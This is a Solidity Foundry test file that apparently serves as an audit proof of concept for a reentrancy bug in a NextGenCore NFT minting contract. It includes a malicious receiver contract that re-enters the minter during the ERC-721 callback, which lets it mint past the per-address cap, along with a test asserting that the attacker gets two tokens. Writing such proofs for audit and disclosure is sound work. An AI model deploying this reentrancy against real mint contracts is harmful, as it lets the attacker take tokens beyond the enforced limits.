// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import "../smart-contracts/NextGenCore.sol";
import "../smart-contracts/INextGenAdmins.sol";
import "../smart-contracts/IRandomizer.sol";
import "../smart-contracts/IMinterContract.sol";

// Admin stub: grants every role so setup calls pass.
contract AdminStub is INextGenAdmins {
    function retrieveGlobalAdmin(address) external pure returns (bool) {
        return true;
    }
    function retrieveFunctionAdmin(address, bytes4) external pure returns (bool) {
        return true;
    }
    function retrieveCollectionAdmin(address, uint256) external pure returns (bool) {
        return true;
    }
    function isAdminContract() external pure returns (bool) {
        return true;
    }
}

// Randomizer stub: calculateTokenHash is a no-op.
contract RandomizerStub is IRandomizer {
    function calculateTokenHash(uint256, uint256, uint256) external {}
    function isRandomizerContract() external pure returns (bool) {
        return true;
    }
}

// Minter stub. It enforces a per-address cap by reading the core's own public
// mint counter before each mint (exactly how the real MinterContract gates
// public-sale mints). It never reverts: if the cap is reached it simply skips.
contract MinterStub is IMinterContract {
    NextGenCore public core;
    uint256 public collectionId;
    uint256 public maxPerAddress;
    uint256 public nextIndex;
    address public mintTo;
    address public mintingAddr;

    function isMinterContract() external pure returns (bool) {
        return true;
    }

    function getEndTime(uint256) external pure returns (uint256) {
        return 0;
    }

    function configure(
        NextGenCore _core,
        uint256 _collectionId,
        uint256 _maxPerAddress,
        uint256 _startIndex,
        address _mintTo,
        address _mintingAddr
    ) external {
        core = _core;
        collectionId = _collectionId;
        maxPerAddress = _maxPerAddress;
        nextIndex = _startIndex;
        mintTo = _mintTo;
        mintingAddr = _mintingAddr;
    }

    // Entry point for the exploit.
    function doMint() external {
        _mintOne();
    }

    // Re-entrancy entry point, called back from the recipient during _safeMint.
    function reenter() external {
        _mintOne();
    }

    function _mintOne() internal {
        uint256 minted = core.retrieveTokensMintedPublicPerAddress(collectionId, mintingAddr);
        if (minted < maxPerAddress) {
            uint256 idx = nextIndex;
            nextIndex = nextIndex + 1;
            // phase != 1 -> counted as public mint
            core.mint(idx, mintingAddr, mintTo, "", 0, collectionId, 2);
        }
    }
}

// Malicious recipient that reenters the minter once during the first callback.
contract AttackerReceiver {
    MinterStub public minter;
    bool public reentered;

    function setMinter(MinterStub _minter) external {
        minter = _minter;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!reentered) {
            reentered = true;
            minter.reenter();
        }
        return 0x150b7a02;
    }
}

// Honest recipient that never reenters.
contract HonestReceiver {
    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }
}

contract NextGenCoreReentrancyTest is Test {
    NextGenCore internal core;
    AdminStub internal admin;
    RandomizerStub internal randomizer;
    MinterStub internal minter;

    uint256 internal constant COLLECTION_ID = 1;
    uint256 internal constant TOTAL_SUPPLY = 100;
    uint256 internal constant MAX_PER_ADDRESS = 1;
    uint256 internal startIndex;

    function setUp() public {
        admin = new AdminStub();
        randomizer = new RandomizerStub();
        core = new NextGenCore("NextGen", "NGEN", address(admin));

        string[] memory emptyScript = new string[](0);
        core.createCollection("col", "artist", "desc", "web", "lic", "baseuri/", "lib", emptyScript);
        core.setCollectionData(COLLECTION_ID, address(0xA11CE), MAX_PER_ADDRESS, TOTAL_SUPPLY, 0);
        core.addRandomizer(COLLECTION_ID, address(randomizer));

        minter = new MinterStub();
        core.addMinterContract(address(minter));

        startIndex = core.viewTokensIndexMin(COLLECTION_ID);
    }

    // PROOF: a single minter call, limited to one mint per address, ends up
    // minting two tokens to the attacker because the public-sale counter is
    // updated only AFTER the _safeMint callback. On the fixed (checks-effects)
    // code the counter is set before the callback, the re-entrant attempt is
    // skipped by the cap, and the attacker receives only one token.
    function test_reentrancyMintsBeyondPerAddressCap() public {
        AttackerReceiver attacker = new AttackerReceiver();
        attacker.setMinter(minter);

        minter.configure(core, COLLECTION_ID, MAX_PER_ADDRESS, startIndex, address(attacker), address(attacker));

        // Kick off a single, cap-respecting public mint.
        minter.doMint();

        // The per-address cap is 1, yet the attacker owns 2 tokens.
        uint256 balance = core.balanceOf(address(attacker));
        assertEq(balance, 2);
    }

    // Sanity: an honest (non-reentering) recipient receives exactly one token
    // under the cap, on both the vulnerable and the fixed code.
    function test_honestMintRespectsCap() public {
        HonestReceiver honest = new HonestReceiver();
        minter.configure(core, COLLECTION_ID, MAX_PER_ADDRESS, startIndex, address(honest), address(honest));

        minter.doMint();

        assertEq(core.balanceOf(address(honest)), 1);
    }

    // Sanity: the circulation supply reflects the minted tokens after the
    // honest mint (one token).
    function test_circulationSupplyAfterHonestMint() public {
        HonestReceiver honest = new HonestReceiver();
        minter.configure(core, COLLECTION_ID, MAX_PER_ADDRESS, startIndex, address(honest), address(honest));

        minter.doMint();

        assertEq(core.viewCirSupply(COLLECTION_ID), 1);
    }
}
